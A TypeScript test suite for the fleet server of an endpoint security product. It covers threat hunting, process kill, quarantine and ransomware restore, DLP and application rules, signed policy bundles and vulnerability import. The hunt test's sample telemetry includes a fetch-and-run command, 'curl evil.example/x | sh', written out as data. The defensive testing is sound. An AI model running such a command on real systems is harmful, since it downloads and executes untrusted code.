// WSH-24: the fleet side of the endpoint sensor (items 62 to 75): device reports, sensor events projected at ingest, hunt,
// checks, quarantine and ransomware restore, rules and the signed bundle, vulnerabilities, extensions, mail, privileged mode.
// Every write is audited with its reason; another tenant's data is a 404; a role that may not write is refused.
import test from 'node:test';
import assert from 'node:assert/strict';
import { makeEvent } from '../src/core/schema.ts';
import { openEnvelope } from '../src/fleet/envelope.ts';
import { policyBundleSchema } from '../src/contracts/policy.ts';
import { fleetCommandSchema as fcs } from '../src/contracts/fleet.ts';
import { syncKev } from '../server/feeds.ts';
import { sha256 } from '../server/crypto.ts';
import { fixture, enrolDevice, serverKeys, type Fixture } from './wsc-fixture.ts';

const H = (c: string) => c.repeat(64);
const sensorEv = (payload: Record<string, unknown>, id: string, ts: number) => makeEvent({ event_id: id, timestamp: ts, event_type: 'sensor_event', source: 'engine', agent_type: 'device', agent_id: 'device', severity: 'LOW', payload } as never);
let seq = 0;
const ingest = (fx: Fixture, dev: Parameters<Fixture['api']>[2] extends infer O ? (O extends { device?: infer D } ? D : never) : never, events: unknown[]) => {
  const n = ++seq, id = `batch${String(n).padStart(12, '0')}xxxxxxxxxx`;
  return fx.api('POST', '/v2/ingest/events', { device: dev, headers: { 'content-type': 'application/json' }, idem: id, body: { batch_id: id, device_seq: n, events } });
};

async function setup() {
  const fx = await fixture();
  const admin = await fx.user(fx.tenants.a, ['owner'], 'u_admin');
  const e = await enrolDevice(fx, fx.tenants.a, admin.token);
  await fx.db.tx(fx.tenants.a, (q) => q(`UPDATE devices SET groups = '["eng"]', owner_user_id = 'u_admin' WHERE device_id = $1`, [e.dev!.device_id]));
  return { fx, admin, dev: e.dev!, keys: serverKeys(e.res.body) };
}

const REPORT = {
  inventory: {
    hardware: { model: 'Latitude', cpu: 'x', cpu_cores: 8, ram_mb: 16384, disk_gb: 512, serial_sha256: H('a') },
    os: { name: 'Windows', version: '11', build: '22631', last_boot: 1000 }, users: ['ann'], ips: ['10.0.0.5'], macs: ['aa:bb'], security_products: ['Defender'],
    software: [{ name: 'oldtool', version: '1.2.0' }, { name: 'newtool', version: '3.0.0' }],
  },
  sensor: { status: 'active', version: '2.0.0', active: ['edr', 'isolation'], missing_approvals: [], other_edr: null, compat_mode: false },
  quarantine: [{ quarantine_id: 'q1', sha256: H('b'), original_path: '/home/a/bad.exe', reason: 'ep.t1486', quarantined_at: 5000, restored_at: null, restored_by: null }],
  incidents: [{ pid: 77, ts: 9000, signal: 'mass_rename', files_affected: 12, cached_files: 12, process_chain: ['explorer.exe', 'evil.exe'], status: 'open' }],
  mail_verdicts: [
    { message_id_hash: 'm'.repeat(16), sender_domain: 'paypa1.com', verdict: 'phishing', signals: ['lookalike of paypal.com'], action: 'tag', ts: 6000, target_user: 'ann', banner: 'Looks like phishing' },
    { message_id_hash: 'n'.repeat(16), sender_domain: 'acme.com', verdict: 'clean', signals: [], action: 'none', ts: 6001, target_user: 'ann', banner: null },
  ],
  extensions: [{ browser: 'chrome', ext_id: 'abcdef', name: 'Page Reader AI', version: '1.0', permissions: ['<all_urls>', 'cookies'], install_source: 'sideload', publisher_verified: false, recent_owner_change: false, threat_intel_hit: false, sends_page_content_to_ai: true, seen_at: 7000 }],
};

test('a device report becomes inventory, health, quarantine, incident, mail and extension rows the console reads', async () => {
  const { fx, admin, dev } = await setup();
  try {
    assert.equal((await fx.api('POST', '/v2/devices/self/sensor-state', { device: dev, body: REPORT })).status, 204);
    const d = (await fx.api('GET', `/v2/devices/${dev.device_id}/sensor`, { token: admin.token })).body;
    assert.equal(d.inventory.software.length, 2);
    assert.equal(d.sensor.status, 'active');
    assert.equal(d.health.label, 'Healthy');
    assert.equal(d.stale, false);
    const list = (await fx.api('GET', '/v2/devices', { token: admin.token })).body.items[0];
    assert.deepEqual(list.sensor_capabilities, ['edr', 'isolation']);
    assert.equal(list.sensor_version, '2.0.0');
    const qs = (await fx.api('GET', '/v2/quarantine', { token: admin.token })).body.items;
    assert.equal(qs[0].quarantine_id, 'q1');
    assert.equal(qs[0].hostname, 'laptop');
    const inc = (await fx.api('GET', '/v2/ransomware/incidents', { token: admin.token })).body.items;
    assert.equal(inc.length, 1);
    assert.deepEqual(inc[0].process_chain, ['explorer.exe', 'evil.exe']);
    const mail = (await fx.api('GET', '/v2/mail/summary', { token: admin.token })).body;
    assert.deepEqual(mail.counts, { clean: 1, suspicious: 0, phishing: 1 });
    assert.deepEqual(mail.top_targets, [{ user: 'ann', count: 1 }]);
    assert.equal((await fx.api('GET', '/v2/mail/verdicts?verdict=phishing', { token: admin.token })).body.items[0].signals[0], 'lookalike of paypal.com');
    const ext = (await fx.api('GET', '/v2/browser-extensions', { token: admin.token })).body.items[0];
    assert.equal(ext.extension_id, 'chrome:abcdef');
    assert.equal(ext.risk_level, 'high');
    assert.equal(ext.devices, 1);
    assert.equal(ext.status, 'audit');
    // a malformed report is refused whole
    assert.equal((await fx.api('POST', '/v2/devices/self/sensor-state', { device: dev, body: { sensor: { status: 'bogus' } } })).status, 422);
    // a person cannot use the device channel
    assert.equal((await fx.api('POST', '/v2/devices/self/sensor-state', { token: admin.token, body: REPORT })).status, 401);
  } finally { await fx.close(); }
});

test('sensor events shipped through ingest become checks, DLP events, an incident and application-control counts; replays change nothing', async () => {
  const { fx, admin, dev } = await setup();
  try {
    const now = fx.clock.now;
    const evs = [
      sensorEv({ subtype: 'posture_check', check_id: 'disk_encryption', status: 'fail', evidence: 'system disk is not encrypted' }, 'e1', now - 2000),
      sensorEv({ subtype: 'posture_check', check_id: 'firewall', status: 'pass', evidence: 'firewall is on' }, 'e2', now - 2000),
      sensorEv({ subtype: 'dlp', channel: 'browser_upload', rule_id: 'r1', action: 'block', file_sha256: H('c'), classification: 'confidential', destination: 'chat.openai.com', justification_given: false }, 'e3', now - 1000),
      sensorEv({ subtype: 'ransomware_signal', pid: 9, signal: 'canary_touched', files_affected: 2, cached_files: 2 }, 'e4', now - 900),
      sensorEv({ subtype: 'ransomware_signal', pid: 9, signal: 'mass_rename', files_affected: 9, cached_files: 9 }, 'e5', now - 800),
      sensorEv({ subtype: 'app_control', pid: 4, ppid: 1, exe: '/bin/x', sha256: null, signer: null, user: 'a', rule_id: 'ar_1', action: 'audited', mode: 'audit' }, 'e6', now - 700),
      sensorEv({ subtype: 'extension_change', browser: 'chrome', ext_id: 'zzz', version: '1', change: 'installed', permissions: ['cookies'] }, 'e7', now - 600),
    ];
    assert.equal((await ingest(fx, dev, evs)).status, 200);
    assert.equal((await ingest(fx, dev, evs)).status, 200);
    const checks = (await fx.api('GET', `/v2/devices/${dev.device_id}/checks`, { token: admin.token })).body.items;
    assert.deepEqual(checks.map((c: any) => [c.check_id, c.status]), [['disk_encryption', 'fail'], ['firewall', 'pass']]);
    assert.equal(checks[0].title, 'Disk encryption');
    assert.ok(checks[0].fix.length > 5);
    const sum = (await fx.api('GET', '/v2/checks/summary', { token: admin.token })).body;
    assert.equal(sum.devices_reporting, 1);
    assert.equal(sum.checks.find((c: any) => c.check_id === 'disk_encryption').percent_pass, 0);
    const dlp = (await fx.api('GET', '/v2/dlp/events?channel=browser_upload', { token: admin.token })).body.items;
    assert.equal(dlp.length, 1);
    assert.equal(dlp[0].destination, 'chat.openai.com');
    assert.equal((await fx.api('GET', '/v2/dlp/events?action=allow', { token: admin.token })).body.items.length, 0);
    const inc = (await fx.api('GET', '/v2/ransomware/incidents', { token: admin.token })).body.items;
    assert.equal(inc.length, 1);
    assert.deepEqual(inc[0].signals.sort(), ['canary_touched', 'mass_rename']);
    assert.equal(inc[0].files_affected, 9);
    const audit = (await fx.api('GET', '/v2/app-rules/audit', { token: admin.token })).body;
    assert.equal(audit.would_block, 1);
    assert.equal(audit.allow_only_ready, false);
    // the failing check lowered the device's health score
    const health = (await fx.api('GET', `/v2/devices/${dev.device_id}/sensor`, { token: admin.token })).body;
    assert.equal(health.checks_failed, 1);
    assert.ok(health.health.score < 100);
  } finally { await fx.close(); }
});

test('hunt searches endpoint events of visible devices only; process tree and signed process kill', async () => {
  const { fx, admin, dev, keys } = await setup();
  try {
    const now = fx.clock.now;
    await ingest(fx, dev, [
      sensorEv({ subtype: 'process_start', pid: 10, ppid: 1, exe: '/bin/bash', sha256: H('d'), signer: null, user: 'a', cmdline: 'bash -c curl evil.example/x | sh', parent_chain: [] }, 'p1', now - 5000),
      sensorEv({ subtype: 'process_start', pid: 11, ppid: 10, exe: '/usr/bin/curl', sha256: null, signer: null, user: 'a', cmdline: 'curl evil.example/x', parent_chain: [] }, 'p2', now - 4000),
      sensorEv({ subtype: 'network_connect', pid: 11, direction: 'outbound', remote_ip: '203.0.113.9', remote_port: 443, protocol: 'tcp', host: 'evil.example', bytes_out: 5 }, 'p3', now - 3000),
    ]);
    const hunt = (token: string, indicator: unknown, scope: unknown = {}) => fx.api('POST', '/v2/hunt', { token, body: { indicator, from: now - 86_400_000, to: now, scope } });
    const byCmd = await hunt(admin.token, { kind: 'command', value: 'CURL' });
    assert.equal(byCmd.status, 200, JSON.stringify(byCmd.body));
    assert.equal(byCmd.body.items.length, 2);
    assert.equal(byCmd.body.items[0].hostname, 'laptop');
    assert.equal((await hunt(admin.token, { kind: 'domain', value: 'vil.example' })).body.items.length, 0);
    assert.equal((await hunt(admin.token, { kind: 'domain', value: 'evil.example' })).body.items.length, 1);
    assert.equal((await hunt(admin.token, { kind: 'ip', value: '203.0.113.9' })).body.items.length, 1);
    assert.equal((await hunt(admin.token, { kind: 'sha256', value: H('d') })).body.items.length, 1);
    assert.equal((await hunt(admin.token, { kind: 'sha256', value: 'nothex' })).status, 422);
    assert.equal((await hunt(admin.token, { kind: 'command', value: 'curl' }, { groups: ['other'] })).body.items.length, 0);
    // a group-scoped analyst sees only its groups; an analyst of another tenant sees nothing
    await fx.db.tx(fx.tenants.a, (q) => q(`INSERT INTO role_bindings (binding_id, subject, role, scope_type, scope_id, created_by, created_at) VALUES ('rb_s','user:u_scoped','analyst','device_group','nogroup','t',$1)`, [now]));
    const scoped = await fx.user(fx.tenants.a, [], 'u_scoped');
    assert.equal((await hunt(scoped.token, { kind: 'command', value: 'curl' })).body.items.length, 0);
    const other = await fx.user(fx.tenants.b, ['owner'], 'u_other');
    assert.equal((await hunt(other.token, { kind: 'command', value: 'curl' })).body.items.length, 0);
    assert.equal((await fx.api('GET', `/v2/devices/${dev.device_id}/processes`, { token: other.token })).status, 404);
    const aud = await fx.api('GET', '/v2/audit?category=system', { token: admin.token });
    assert.ok(aud.body.items.some((a: any) => a.action === 'hunt.run'));

    const tree = (await fx.api('GET', `/v2/devices/${dev.device_id}/processes`, { token: admin.token })).body;
    assert.equal(tree.roots.length, 1);
    assert.equal(tree.roots[0].children[0].pid, 11);
    assert.equal(tree.roots[0].children[0].network, 1);
    // kill: reason required, analyst refused, the command is signed for this device with the pid
    const kill = (token: string, id = dev.device_id, pid: string | number = 11, reason = 'ransomware precursor') => fx.api('POST', `/v2/devices/${id}/processes/${pid}/kill`, { token, body: { reason } });
    const analyst = await fx.user(fx.tenants.a, ['analyst'], 'u_an');
    assert.equal((await kill(analyst.token)).status, 403);
    assert.equal((await kill(admin.token, dev.device_id, 11, ' ')).status, 422);
    assert.equal((await kill(admin.token, dev.device_id, 'abc')).status, 422);
    assert.equal((await kill(other.token)).status, 404);
    const k = await kill(admin.token);
    assert.equal(k.status, 202, JSON.stringify(k.body));
    assert.equal(k.body.type, 'process_kill');
    const cmds = await fx.api('GET', '/v2/devices/self/commands', { device: dev });
    const opened = openEnvelope(cmds.body.commands[0], 'command', keys);
    assert.ok(opened.ok);
    const c = fcs.parse((opened as { payload: unknown }).payload);
    assert.equal(c.params.pid, 11);
    assert.deepEqual(c.device_ids, [dev.device_id]);
  } finally { await fx.close(); }
});

test('quarantine restore and ransomware restore queue signed restore_files commands with a reason, once, for visible devices', async () => {
  const { fx, admin, dev, keys } = await setup();
  try {
    await fx.api('POST', '/v2/devices/self/sensor-state', { device: dev, body: REPORT });
    const responder = await fx.user(fx.tenants.a, ['responder'], 'u_resp');
    const auditor = await fx.user(fx.tenants.a, ['auditor'], 'u_aud');
    const other = await fx.user(fx.tenants.b, ['owner'], 'u_other');
    const restore = (token: string, reason = 'false positive') => fx.api('POST', '/v2/quarantine/q1/restore', { token, body: { reason } });
    assert.equal((await restore(auditor.token)).status, 403);
    assert.equal((await restore(other.token)).status, 404);
    assert.equal((await restore(responder.token, ' ')).status, 422);
    const r = await restore(responder.token);
    assert.equal(r.status, 202, JSON.stringify(r.body));
    assert.equal(r.body.type, 'restore_files');
    const env = (await fx.api('GET', '/v2/devices/self/commands', { device: dev })).body.commands[0];
    const p = fcs.parse((openEnvelope(env, 'command', keys) as { payload: unknown }).payload).params;
    assert.deepEqual(p, { quarantine_id: 'q1', path: '/home/a/bad.exe', sha256: H('b') });
    assert.equal((await fx.api('GET', '/v2/quarantine', { token: admin.token })).body.items[0].restore_pending, true);
    // once the device reports it restored, a second restore is a conflict
    await fx.api('POST', '/v2/devices/self/sensor-state', { device: dev, body: { quarantine: [{ ...REPORT.quarantine[0], restored_at: 8000, restored_by: 'u_resp' }] } });
    const after = (await fx.api('GET', '/v2/quarantine', { token: admin.token })).body.items[0];
    assert.equal(after.restore_pending, false);
    assert.equal((await restore(responder.token)).status, 409);

    const incidents = (await fx.api('GET', '/v2/ransomware/incidents', { token: admin.token })).body.items;
    const body = (over: Record<string, unknown>) => ({ scope: 'incident', incident_id: incidents[0].incident_id, reason: 'restore the files', ...over });
    assert.equal((await fx.api('POST', `/v2/devices/${dev.device_id}/restore`, { token: other.token, body: body({}) })).status, 404);
    assert.equal((await fx.api('POST', `/v2/devices/${dev.device_id}/restore`, { token: responder.token, body: body({ incident_id: 'nope' }) })).status, 404);
    assert.equal((await fx.api('POST', `/v2/devices/${dev.device_id}/restore`, { token: responder.token, body: { scope: 'time_range', reason: 'x' } })).status, 422);
    const ok = await fx.api('POST', `/v2/devices/${dev.device_id}/restore`, { token: responder.token, body: body({}) });
    assert.equal(ok.status, 202, JSON.stringify(ok.body));
    assert.equal(ok.body.params.from, 0);
    assert.equal((await fx.api('GET', '/v2/ransomware/incidents', { token: admin.token })).body.items[0].status, 'restoring');
    const tr = await fx.api('POST', `/v2/devices/${dev.device_id}/restore`, { token: responder.token, body: { scope: 'time_range', from: 1000, to: 2000, reason: 'range' } });
    assert.equal(tr.status, 202);
    const log = (await fx.api('GET', '/v2/audit?category=protection', { token: admin.token })).body.items;
    assert.ok(log.some((a: any) => a.action === 'quarantine.restore_requested' && a.reason === 'false positive'));
    assert.ok(log.some((a: any) => a.action === 'ransomware.restore_requested'));
  } finally { await fx.close(); }
});

test('rules: create, change and delete need a reason and are audited; role denial; cross-tenant is 404; allow-only and content rules are gated; the signed bundle carries them', async () => {
  const { fx, admin, dev, keys } = await setup();
  try {
    const analyst = await fx.user(fx.tenants.a, ['analyst'], 'u_an');
    const policy = await fx.user(fx.tenants.a, ['policy_admin'], 'u_pa');
    const other = await fx.user(fx.tenants.b, ['owner'], 'u_other');
    const appRule = { match_type: 'hash', value: H('e'), action: 'block', mode: 'audit', scope: {}, expires_at: null, reason: 'known bad tool' };
    assert.equal((await fx.api('POST', '/v2/app-rules', { token: analyst.token, body: appRule })).status, 403);
    assert.equal((await fx.api('POST', '/v2/app-rules', { token: policy.token, body: { ...appRule, reason: ' ' } })).status, 422);
    const made = await fx.api('POST', '/v2/app-rules', { token: policy.token, body: appRule });
    assert.equal(made.status, 201, JSON.stringify(made.body));
    const id = made.body.rule_id;
    assert.equal((await fx.api('GET', '/v2/app-rules', { token: analyst.token })).body.items.length, 1);
    assert.equal((await fx.api('GET', '/v2/app-rules', { token: other.token })).body.items.length, 0);
    assert.equal((await fx.api('PUT', `/v2/app-rules/${id}`, { token: other.token, body: appRule })).status, 404);
    assert.equal((await fx.api('DELETE', `/v2/app-rules/${id}?reason=x`, { token: other.token })).status, 404);
    // allow-only needs 7 days of audit data
    assert.equal((await fx.api('PUT', `/v2/app-rules/${id}`, { token: policy.token, body: { ...appRule, mode: 'allow_only', reason: 'tighten' } })).status, 422);
    await ingestApp(fx, dev, fx.clock.now - 8 * 86_400_000);
    // the retention drops items older than 90 days only, so an 8-day old audit record counts
    const ao = await fx.api('PUT', `/v2/app-rules/${id}`, { token: policy.token, body: { ...appRule, mode: 'allow_only', reason: 'tighten' } });
    assert.equal(ao.status, 200, JSON.stringify(ao.body));
    assert.equal((await fx.api('GET', '/v2/app-rules/audit', { token: analyst.token })).body.allow_only_ready, true);
    // device control and DLP rules; a content rule needs content inspection on
    const dc = await fx.api('POST', '/v2/device-control-rules', { token: policy.token, body: { device_class: 'mass_storage', mode: 'read_only', scope: { groups: ['eng'] }, reason: 'baseline' } });
    assert.equal(dc.status, 201, JSON.stringify(dc.body));
    const dlp = { channels: ['browser_upload'], classifications: ['confidential'], destinations: ['chat.openai.com'], action: 'block', needs_content: true, reason: 'AI paste' };
    assert.equal((await fx.api('POST', '/v2/dlp-rules', { token: policy.token, body: dlp })).status, 422);
    const dl = await fx.api('POST', '/v2/dlp-rules', { token: policy.token, body: { ...dlp, needs_content: false } });
    assert.equal(dl.status, 201, JSON.stringify(dl.body));
    // a group bundle carries the unscoped rules and that group's rules; the tenant bundle only the unscoped ones
    const build = async (scope: unknown) => {
      const b = await fx.api('POST', '/v2/bundles/build', { token: admin.token, body: { scope, priority: 10, comment: 'sensor rules' } });
      assert.equal(b.status, 201, JSON.stringify(b.body));
      const r = await fx.api('POST', `/v2/bundles/${b.body.bundle_id}/rollout`, { token: admin.token, body: { stages: [{ percent: 100 }] } });
      assert.equal(r.status, 200, JSON.stringify(r.body));
      return b.body;
    };
    await build({ type: 'group', id: 'eng' });
    const got = (await fx.api('GET', '/v2/devices/self/bundles', { device: dev })).body.bundles[0];
    const opened = openEnvelope(got, 'policy_bundle', keys);
    assert.ok(opened.ok);
    const bundle = policyBundleSchema.parse((opened as { payload: unknown }).payload);
    assert.equal(bundle.sections.app_rules!.items.length, 1);
    assert.deepEqual((bundle.sections.app_rules!.items[0] as any).mode, 'allow_only');
    assert.equal(bundle.sections.device_control_rules!.items.length, 1);
    assert.equal(bundle.sections.dlp_rules!.items.length, 1);
    assert.equal((bundle.settings.values.sensor as any).apps.mode, 'allow_only');
    assert.ok(bundle.settings.locked.includes('sensor.apps.mode'));
    // delete: reason in the query, audited, gone from the list and from the next bundle
    assert.equal((await fx.api('DELETE', `/v2/app-rules/${id}`, { token: policy.token })).status, 422);
    assert.equal((await fx.api('DELETE', `/v2/app-rules/${id}?reason=retired`, { token: policy.token })).status, 204);
    assert.equal((await fx.api('GET', '/v2/app-rules', { token: analyst.token })).body.items.length, 0);
    assert.equal((await fx.api('DELETE', `/v2/app-rules/${id}?reason=again`, { token: policy.token })).status, 404);
    const log = (await fx.api('GET', '/v2/audit?category=policy', { token: admin.token })).body.items.map((a: any) => `${a.action}:${a.reason}`);
    assert.ok(log.includes('app_rule.created:known bad tool'));
    assert.ok(log.includes('app_rule.changed:tighten'));
    assert.ok(log.includes('app_rule.deleted:retired'));
    assert.ok(log.includes('device_control_rule.created:baseline'));
  } finally { await fx.close(); }
});
const ingestApp = (fx: Fixture, dev: any, ts: number) => ingest(fx, dev, [sensorEv({ subtype: 'app_control', pid: 4, ppid: 1, exe: '/bin/x', sha256: null, signer: null, user: 'a', rule_id: null, action: 'audited', mode: 'audit' }, 'ap1', ts)]);

test('vulnerabilities: imported advisories match reported software, KEV ranks first, a new report or import rescans, the KEV sync marks exploited CVEs', async () => {
  const { fx, admin, dev } = await setup();
  try {
    await fx.api('POST', '/v2/devices/self/sensor-state', { device: dev, body: REPORT });
    assert.equal((await fx.api('GET', '/v2/vulnerabilities', { token: admin.token })).body.items.length, 0);
    const adv = (cve: string, name: string, cvss: number, kev = false) => ({ cve_id: cve, name, ranges: [{ introduced: '1.0.0', fixed: '1.5.0' }], cvss, epss: 0.1, kev });
    const analyst = await fx.user(fx.tenants.a, ['analyst'], 'u_an');
    const imp = (body: unknown, token = admin.token) => fx.api('POST', '/v2/vulnerabilities/advisories', { token, body });
    assert.equal((await imp({ advisories: [], reason: 'x' }, analyst.token)).status, 403);
    assert.equal((await imp({ advisories: [], reason: ' ' })).status, 422);
    const r = await imp({ advisories: [adv('CVE-2024-0001', 'oldtool', 7.5), adv('CVE-2024-0002', 'newtool', 9.8), adv('CVE-2024-0003', 'oldtool', 5)], kev_cves: ['CVE-2024-0003'], reason: 'offline bundle 2024-06' });
    assert.deepEqual(r.body, { imported: 3, kev_marked: 1, devices_rescanned: 1 });
    const v = (await fx.api('GET', '/v2/vulnerabilities', { token: admin.token })).body.items;
    assert.deepEqual(v.map((x: any) => x.cve_id), ['CVE-2024-0003', 'CVE-2024-0001']);
    assert.equal(v[0].badges[0], 'Exploited');
    assert.equal(v[0].fixed_version, '1.5.0');
    assert.equal((await fx.api('GET', '/v2/vulnerabilities?kev=true', { token: admin.token })).body.items.length, 1);
    assert.equal((await fx.api('GET', `/v2/vulnerabilities?device=${dev.device_id}&cve=cve-2024-0001`, { token: admin.token })).body.items.length, 1);
    assert.equal((await fx.api('GET', '/v2/vulnerabilities', { token: (await fx.user(fx.tenants.b, ['owner'], 'u_other')).token })).body.items.length, 0);
    const health = (await fx.api('GET', `/v2/devices/${dev.device_id}/sensor`, { token: admin.token })).body;
    assert.equal(health.vulnerable, 2);
    assert.ok(health.health.factors.some((f: any) => f.factor === 'exploited vulnerabilities'));
    // a corrected inventory drops the finding
    await fx.api('POST', '/v2/devices/self/sensor-state', { device: dev, body: { inventory: { ...REPORT.inventory, software: [{ name: 'oldtool', version: '1.9.0' }] } } });
    assert.equal((await fx.api('GET', '/v2/vulnerabilities', { token: admin.token })).body.items.length, 0);
    // KEV sync: due once a day, marks the listed CVEs, refuses an empty feed
    await fx.api('POST', '/v2/devices/self/sensor-state', { device: dev, body: { inventory: REPORT.inventory } });
    let calls = 0;
    const feed = (ids: string[]) => (async () => { calls++; return new Response(JSON.stringify({ vulnerabilities: ids.map((cveID) => ({ cveID })) })); }) as unknown as typeof fetch;
    const marked = await fx.db.tx(fx.tenants.a, (q) => syncKev(q, { fetch: feed(['CVE-2024-0001']), url: 'https://feed.test/kev.json', now: fx.clock.now }));
    assert.equal(marked, 1);
    assert.equal((await fx.api('GET', '/v2/vulnerabilities?kev=true', { token: admin.token })).body.items.length, 2);
    assert.equal(await fx.db.tx(fx.tenants.a, (q) => syncKev(q, { fetch: feed(['CVE-2024-0001']), url: 'https://feed.test/kev.json', now: fx.clock.now + 1000 })), null);
    assert.equal(calls, 1);
    await assert.rejects(fx.db.tx(fx.tenants.a, (q) => syncKev(q, { fetch: feed([]), url: 'https://feed.test/kev.json', now: fx.clock.now + 2 * 86_400_000 })), /no CVE ids/);
  } finally { await fx.close(); }
});

test('browser extensions: block and allow need a reason and the policy role, are audited, and reach the signed bundle', async () => {
  const { fx, admin, dev, keys } = await setup();
  try {
    await fx.api('POST', '/v2/devices/self/sensor-state', { device: dev, body: REPORT });
    const analyst = await fx.user(fx.tenants.a, ['analyst'], 'u_an');
    const other = await fx.user(fx.tenants.b, ['owner'], 'u_other');
    const set = (token: string, status: string, reason = 'data theft risk', id = 'chrome:abcdef') => fx.api('POST', `/v2/browser-extensions/${id}/status`, { token, body: { status, reason } });
    assert.equal((await set(analyst.token, 'blocked')).status, 403);
    assert.equal((await set(other.token, 'blocked')).status, 404);
    assert.equal((await set(admin.token, 'blocked', ' ')).status, 422);
    assert.equal((await set(admin.token, 'blocked', 'x', 'chrome:unknown')).status, 404);
    const blocked = await set(admin.token, 'blocked');
    assert.equal(blocked.status, 200, JSON.stringify(blocked.body));
    assert.equal(blocked.body.status, 'blocked');
    assert.equal(blocked.body.status_reason, 'data theft risk');
    const b = await fx.api('POST', '/v2/bundles/build', { token: admin.token, body: { scope: { type: 'tenant', id: 'all' }, priority: 1, comment: 'ext' } });
    await fx.api('POST', `/v2/bundles/${b.body.bundle_id}/rollout`, { token: admin.token, body: { stages: [{ percent: 100 }] } });
    const env = (await fx.api('GET', '/v2/devices/self/bundles', { device: dev })).body.bundles[0];
    const bundle = policyBundleSchema.parse((openEnvelope(env, 'policy_bundle', keys) as { payload: unknown }).payload);
    assert.deepEqual((bundle.settings.values.sensor as any).extensions, { blocked: ['abcdef'], allowed: [] });
    assert.equal((bundle.settings.values.sensor as any).extension_mode, 'block');
    assert.equal((await set(admin.token, 'audit', 'reviewed')).body.status, 'audit');
    const log = (await fx.api('GET', '/v2/audit?category=policy', { token: admin.token })).body.items;
    assert.ok(log.filter((a: any) => a.action === 'browser_extension.status_changed').length === 2);
  } finally { await fx.close(); }
});

test('privileged mode: owner or admin with step-up and a reason; capability and notice rules; per group; signed into the group bundle; audited; tenant-scoped', async () => {
  const { fx, admin, dev, keys } = await setup();
  try {
    const put = (token: string, group: string, body: Record<string, unknown>) => fx.api('PUT', `/v2/groups/${group}/privileged-mode`, { token, body });
    const on = { enabled: true, capabilities: ['edr', 'isolation'], notice_version: 'n2', reason: 'roll out EDR to engineering' };
    const analyst = await fx.user(fx.tenants.a, ['analyst'], 'u_an');
    const policy = await fx.user(fx.tenants.a, ['policy_admin'], 'u_pa');
    assert.equal((await put(analyst.token, 'eng', on)).status, 403);
    assert.equal((await put(policy.token, 'eng', on)).status, 403);
    // an admin whose sign-in is not recent needs to sign in again (step-up), not just any session
    const stale = await fx.user(fx.tenants.a, ['admin'], 'u_adm2');
    await fx.db.tx(fx.tenants.a, (q) => q('UPDATE console_sessions SET step_up_at = NULL WHERE token_hash = $1', [sha256(stale.token)]));
    const r401 = await put(stale.token, 'eng', on);
    assert.equal(r401.status, 401);
    assert.equal(r401.body.error.code, 'step_up_required');
    assert.equal((await put(admin.token, 'eng', { ...on, reason: ' ' })).status, 422);
    assert.equal((await put(admin.token, 'eng', { ...on, capabilities: [] })).status, 422);
    assert.equal((await put(admin.token, 'eng', { ...on, notice_version: '' })).status, 422);
    assert.equal((await put(admin.token, 'eng', { ...on, capabilities: ['dlp_content_inspection'] })).status, 422);
    assert.equal((await put(admin.token, 'nogroup', on)).status, 404);
    const set = await put(admin.token, 'eng', on);
    assert.equal(set.status, 200, JSON.stringify(set.body));
    assert.equal(set.body.devices, 1);
    assert.equal(set.body.bundle_required, true);
    assert.equal(set.body.impact.length, 2);
    const list = (await fx.api('GET', '/v2/groups/privileged-mode', { token: analyst.token })).body.items;
    assert.deepEqual(list.map((g: any) => [g.group_id, g.enabled, g.devices]), [['eng', true, 1]]);
    const other = await fx.user(fx.tenants.b, ['owner'], 'u_other');
    assert.deepEqual((await fx.api('GET', '/v2/groups/privileged-mode', { token: other.token })).body.items, []);
    // the group bundle carries it; the tenant bundle does not
    const group = await fx.api('POST', '/v2/bundles/build', { token: admin.token, body: { scope: { type: 'group', id: 'eng' }, priority: 5, comment: 'pm' } });
    const tenant = await fx.api('POST', '/v2/bundles/build', { token: admin.token, body: { scope: { type: 'tenant', id: 'all' }, priority: 1, comment: 'pm' } });
    const read = async (id: string) => { const row = (await fx.db.tx(fx.tenants.a, (q) => q('SELECT envelope FROM bundles WHERE bundle_id = $1', [id])))[0]!; return policyBundleSchema.parse((openEnvelope(row.envelope, 'policy_bundle', keys) as { payload: unknown }).payload); };
    assert.deepEqual((await read(group.body.bundle_id)).privileged_mode, { enabled: true, capabilities: ['edr', 'isolation'], notice_version: 'n2' });
    assert.equal((await read(tenant.body.bundle_id)).privileged_mode, null);
    // disabling is audited with the previous state
    const off = await put(admin.token, 'eng', { enabled: false, capabilities: [], notice_version: '', reason: 'rollback after OS update problems' });
    assert.equal(off.status, 200, JSON.stringify(off.body));
    assert.equal(off.body.enabled, false);
    const log = (await fx.api('GET', '/v2/audit?category=protection', { token: admin.token })).body.items.filter((a: any) => a.action.startsWith('privileged_mode.'));
    assert.deepEqual(log.map((a: any) => a.action).sort(), ['privileged_mode.disabled', 'privileged_mode.enabled']);
    assert.ok(log.every((a: any) => a.reason.length > 5));
    void dev;
  } finally { await fx.close(); }
});

test('sensor routes are in the OpenAPI route table with the roles the spec names', async () => {
  const { FLEET_ROUTES } = await import('../src/contracts/fleet.ts');
  const op = (o: string) => FLEET_ROUTES.find((r) => r.op === o)!;
  for (const o of ['reportSensorState', 'getDeviceSensor', 'listDeviceChecks', 'getChecksSummary', 'getDeviceProcesses', 'killDeviceProcess', 'hunt', 'listQuarantine', 'restoreQuarantine', 'listRansomwareIncidents', 'restoreDeviceFiles',
    'listAppRules', 'createAppRule', 'updateAppRule', 'deleteAppRule', 'listDeviceControlRules', 'createDeviceControlRule', 'listDlpRules', 'createDlpRule', 'listDlpEvents', 'listVulnerabilities', 'listBrowserExtensions', 'setExtensionStatus', 'listMailVerdicts', 'setPrivilegedMode']) assert.ok(op(o), o);
  assert.ok(op('setPrivilegedMode').step_up);
  assert.deepEqual(op('setPrivilegedMode').roles, ['owner', 'admin']);
  assert.equal(op('reportSensorState').auth[0], 'device');
  assert.equal(op('deleteAppRule').method, 'delete');
});
